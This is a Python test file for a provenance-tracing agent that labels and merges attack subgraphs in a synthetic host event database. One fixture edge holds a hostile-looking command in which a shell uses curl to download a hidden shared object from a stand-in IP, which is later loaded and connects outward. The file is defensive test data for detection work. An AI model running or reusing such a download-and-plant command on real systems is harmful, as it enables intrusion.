"""阶段 3.3：Trace Agent 与子图合并单元测试（纯通用盲测合成图，不依赖训练集）。"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from typing import Any

from submission_agent.provenance.agents.model_client import MockModelBackend, ModelClient
from submission_agent.provenance.agents.trace import run_trace_stage
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import FIXED_MODEL_NAME, AppConfig
from submission_agent.provenance.storage.db import (
    create_secondary_indexes,
    init_schema,
    open_writer_connection,
    verify_and_finalize_db,
)
from submission_agent.provenance.storage.run_store import RunStore

SEC = 1_000_000
BASE_T = 1_725_000_000 * SEC


def _build_blind_multi_branch_db(db_path: Path) -> dict[str, int]:
    """构造通用多分支盲测图：父进程 -> 启动器 -> 落地载荷 -> 加载执行 -> 外联；另有一条共享公共主机的无关进程。"""
    conn = open_writer_connection(db_path)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [("scenario_id", "BLIND-X99"), ("build_id", "build-x99"), ("fts5_enabled", "false")],
    )

    def add_ent(eid: int, etype: str, key: str, name: str, host_id: int | None = None) -> None:
        conn.execute(
            "INSERT INTO entities(entity_id, type, canonical_key, display_name, host_id, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, '{}');",
            (eid, etype, key, name, host_id),
        )

    def add_proc(eid: int, host_id: int, pid: int, img: str, parent_id: int | None, start_us: int) -> None:
        add_ent(eid, "PROCESS", f"proc:{host_id}:{pid}:{eid}", img, host_id)
        conn.execute(
            "INSERT INTO process_instances(entity_id, host_id, pid, start_us, image_key, parent_id, status) "
            "VALUES (?, ?, ?, ?, ?, ?, 'RESOLVED');",
            (eid, host_id, pid, start_us, img.lower(), parent_id),
        )

    add_ent(1, "HOST", "srv-unknown-7.internal", "srv-unknown-7.internal")
    add_proc(2, 1, 100, "systemd", None, BASE_T)
    add_proc(3, 1, 210, "worker_daemon", 2, BASE_T + 5 * SEC)
    add_proc(4, 1, 320, "sh", 3, BASE_T + 15 * SEC)
    add_ent(5, "FILE", "1:/var/tmp/.cache.so", "/var/tmp/.cache.so", 1)
    add_ent(6, "FLOW", "flow:s1:Cxyz", "10.9.0.7:41111->198.51.100.44:8443", 1)
    conn.execute(
        "INSERT INTO flows(flow_id, sensor, uid, src_ip, src_port, dst_ip, dst_port, proto, start_us, end_us) "
        "VALUES (6, 's1', 'Cxyz', '10.9.0.7', 41111, '198.51.100.44', 8443, 'tcp', ?, ?);",
        (BASE_T + 40 * SEC, BASE_T + 60 * SEC),
    )
    add_proc(7, 1, 999, "cron_backup", 2, BASE_T + 20 * SEC)
    add_ent(8, "FILE", "1:/var/log/backup.log", "/var/log/backup.log", 1)

    edges = [
        (101, "SPAWN", 2, 3, BASE_T + 5 * SEC, None, 20.0, {"command_line": "/usr/bin/worker_daemon"}),
        (102, "SPAWN", 3, 4, BASE_T + 15 * SEC, None, 75.0, {"command_line": "sh -c curl http://198.51.100.44/a -o /var/tmp/.cache.so"}),
        (103, "CREATE_FILE", 4, 5, BASE_T + 25 * SEC, None, 80.0, {"file_path": "/var/tmp/.cache.so"}),
        (104, "LOAD_MODULE", 4, 5, BASE_T + 35 * SEC, None, 85.0, {"file_path": "/var/tmp/.cache.so"}),
        (105, "CONNECT", 4, 6, BASE_T + 40 * SEC, 6, 78.0, {"dst_ip": "198.51.100.44", "dst_port": 8443}),
        (106, "WRITE_FILE", 7, 8, BASE_T + 30 * SEC, None, 15.0, {"file_path": "/var/log/backup.log"}),
    ]
    for idx, (eid, rel, s, o, ts, fid, rank, attrs) in enumerate(edges, start=1):
        pid = f"pr-x99-{eid:04d}"
        conn.execute(
            "INSERT INTO raw_evidence(physical_id, filepath, record_index, source, observed_us, raw_text, raw_hash, parse_status) "
            "VALUES (?, 'data/srv-unknown-7/ecar.json', ?, 'ECAR', ?, '{}', ?, 'OK');",
            (pid, idx, ts, hashlib.sha256(b"{}").hexdigest()),
        )
        conn.execute(
            "INSERT INTO edges(edge_id, relation, subject_id, object_id, start_us, end_us, observed_min_us, observed_max_us, "
            "precision_us, host_id, flow_id, outcome, resolution_status, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?, 1000, 1, ?, 'success', 'RESOLVED', ?);",
            (eid, rel, s, o, ts, ts, ts, ts, fid, json.dumps(attrs, ensure_ascii=False)),
        )
        conn.execute(
            "INSERT INTO edge_evidence(edge_id, physical_id, role, match_strength, basis_json) "
            "VALUES (?, ?, 'DIRECT', 'EXACT', '{}');",
            (eid, pid),
        )
        for fv in ("v1", "v2", "v3"):
            conn.execute(
                "INSERT INTO edge_features(feature_version, edge_id, rule_score, rarity_score, context_score, rank_score, feature_json) "
                "VALUES (?, ?, ?, ?, 0.0, ?, '{}');",
                (fv, eid, rank, rank, rank),
            )

    conn.commit()
    create_secondary_indexes(conn)
    verify_and_finalize_db(conn)
    conn.close()
    return {"e101": 101, "e102": 102, "e103": 103, "e104": 104, "e105": 105, "e106": 106}


def _make_scripted_client(responses: list[dict[str, Any] | str]) -> ModelClient:
    queue = list(responses)

    def _handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> dict[str, Any] | str:
        if not queue:
            return {"decisions": [], "causal_links": [], "next_queries": [], "unresolved_questions": []}
        return queue.pop(0)

    cfg = AppConfig()
    budget = BudgetManager(cfg.budget, cfg.model)
    return ModelClient.from_env(cfg.model, budget, mock_backend=MockModelBackend(_handler))


def test_trace_agent_repair_invalid_id_and_reject_out_of_order(tmp_path: Path) -> None:
    """首次输出编造 edge_id 时触发修复；倒序因果边在提交层被拒绝；攻击与上下文正确区分。"""
    fact_db = tmp_path / "provenance.sqlite"
    run_db = tmp_path / "run.sqlite"
    _build_blind_multi_branch_db(fact_db)

    with RunStore(run_db) as store:
        store.init_run(
            run_id="r-repair",
            scenario_id="BLIND-X99",
            build_id="build-x99",
            feature_version="v1",
            config_hash="cfg",
        )
        gid, _ = store.commit_seed_decision(
            run_id="r-repair",
            edge_id=104,
            verdict="SUSPICIOUS",
            confidence="HIGH",
            priority=90.0,
            hypothesis="suspicious shared object load",
            support_edge_ids=[],
            questions=["who created /var/tmp/.cache.so?"],
            reason="seed",
            detection_basis={},
            model=FIXED_MODEL_NAME,
            prompt_version="seed-v1",
            create_trace_tasks=True,
        )
        assert gid is not None

    scripted = _make_scripted_client(
        [
            {
                "decisions": [{"edge_id": 88888, "verdict": "ACCEPT_ATTACK", "confidence": "HIGH", "reason": "hallucinated"}],
                "causal_links": [],
                "next_queries": [],
                "unresolved_questions": [],
            },
            {
                "decisions": [
                    {"edge_id": 103, "verdict": "ACCEPT_ATTACK", "confidence": "HIGH", "reason": "dropped payload"},
                    {"edge_id": 102, "verdict": "ACCEPT_CONTEXT", "confidence": "MEDIUM", "reason": "parent shell"},
                ],
                "causal_links": [
                    {
                        "from_edge_id": 103,
                        "to_edge_id": 104,
                        "type": "FILE_PRODUCER",
                        "strength": "STRONG",
                        "evidence_ids": ["pr-x99-0103"],
                        "reason": "created then loaded",
                    },
                    {
                        "from_edge_id": 104,
                        "to_edge_id": 103,
                        "type": "BAD_REVERSE",
                        "strength": "WEAK",
                        "evidence_ids": ["pr-x99-0104"],
                        "reason": "invalid reverse time",
                    },
                ],
                "next_queries": [],
                "unresolved_questions": [],
            },
            {
                "decisions": [
                    {"edge_id": 105, "verdict": "ACCEPT_ATTACK", "confidence": "HIGH", "reason": "c2 connect"},
                ],
                "causal_links": [
                    {
                        "from_edge_id": 104,
                        "to_edge_id": 105,
                        "type": "PROCESS_ACTIVITY",
                        "strength": "STRONG",
                        "evidence_ids": ["pr-x99-0105"],
                        "reason": "subsequent connect by same process",
                    }
                ],
                "next_queries": [],
                "unresolved_questions": [],
            },
        ]
    )

    summary = run_trace_stage(
        fact_db,
        run_db,
        model_client=scripted,
        run_id="r-repair",
        config=AppConfig(),
        max_steps=10,
    )
    assert summary.stop_reason == "COMPLETE"
    assert summary.model_calls == 3

    with RunStore(run_db) as store:
        members = {m["edge_id"]: m["role"] for m in store.list_graph_members(gid)}
        assert members[103] == "ATTACK"
        assert members[102] == "CONTEXT"
        assert members[105] == "ATTACK"
        assert 88888 not in members

        links = store.list_causal_links(gid)
        link_pairs = {(lk["from_edge_id"], lk["to_edge_id"]) for lk in links}
        assert (103, 104) in link_pairs
        assert (104, 105) in link_pairs
        assert (104, 103) not in link_pairs


def test_trace_agent_merges_shared_attack_graphs_and_keeps_unrelated_separate(tmp_path: Path) -> None:
    """共享明确攻击边的两个 seed 子图经验证后合并；无关进程子图不合并。"""
    fact_db = tmp_path / "provenance.sqlite"
    run_db = tmp_path / "run.sqlite"
    _build_blind_multi_branch_db(fact_db)

    def _dynamic_handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> dict[str, Any]:
        payload = json.loads(messages[-1]["content"])
        if "merge_proposals" in payload:
            return {
                "judgments": [
                    {
                        "source_graph_id": p["source_graph_id"],
                        "target_graph_id": p["target_graph_id"],
                        "decision": "MERGE",
                        "reason": p["reason"],
                    }
                    for p in payload["merge_proposals"]
                ]
            }
        cands = payload.get("candidates") or []
        decisions = [
            {
                "edge_id": c["edge_id"],
                "verdict": "ACCEPT_ATTACK" if c["risk_score"] >= 70.0 else "ACCEPT_CONTEXT",
                "confidence": "HIGH",
                "reason": c["relation_reason"],
            }
            for c in cands[:4]
        ]
        return {
            "decisions": decisions,
            "causal_links": [],
            "next_queries": [],
            "unresolved_questions": [],
        }

    cfg = AppConfig()
    budget = BudgetManager(cfg.budget, cfg.model)
    client = ModelClient.from_env(cfg.model, budget, mock_backend=MockModelBackend(_dynamic_handler))

    with RunStore(run_db) as store:
        store.init_run(
            run_id="r-merge",
            scenario_id="BLIND-X99",
            build_id="build-x99",
            feature_version="v1",
            config_hash=cfg.config_hash(),
        )
        # Seed 1 (103 CREATE_FILE) 与 Seed 2 (105 CONNECT) 都会追到高分攻击边 104 (LOAD_MODULE)
        # Seed 3 (106 cron_backup) 仅共享主机，不共享攻击边
        g1, _ = store.commit_seed_decision(
            run_id="r-merge", edge_id=103, verdict="SUSPICIOUS", confidence="HIGH", priority=90.0,
            hypothesis="drop", support_edge_ids=[], questions=[], reason="s1",
            detection_basis={}, model=FIXED_MODEL_NAME, prompt_version="seed-v1", create_trace_tasks=True,
        )
        g2, _ = store.commit_seed_decision(
            run_id="r-merge", edge_id=105, verdict="SUSPICIOUS", confidence="HIGH", priority=85.0,
            hypothesis="c2", support_edge_ids=[], questions=[], reason="s2",
            detection_basis={}, model=FIXED_MODEL_NAME, prompt_version="seed-v1", create_trace_tasks=True,
        )
        g3, _ = store.commit_seed_decision(
            run_id="r-merge", edge_id=106, verdict="SUSPICIOUS", confidence="LOW", priority=30.0,
            hypothesis="backup", support_edge_ids=[], questions=[], reason="s3",
            detection_basis={}, model=FIXED_MODEL_NAME, prompt_version="seed-v1", create_trace_tasks=True,
        )
        assert g1 and g2 and g3

    summary = run_trace_stage(
        fact_db,
        run_db,
        model_client=client,
        run_id="r-merge",
        config=cfg,
        max_steps=20,
    )
    assert summary.graphs_merged >= 1

    with RunStore(run_db) as store:
        # g1 与 g2 已合并到同一 canonical graph，而 g3 保持独立
        assert store.resolve_canonical_graph_id(g1) == store.resolve_canonical_graph_id(g2)
        assert store.resolve_canonical_graph_id(g3) != store.resolve_canonical_graph_id(g1)
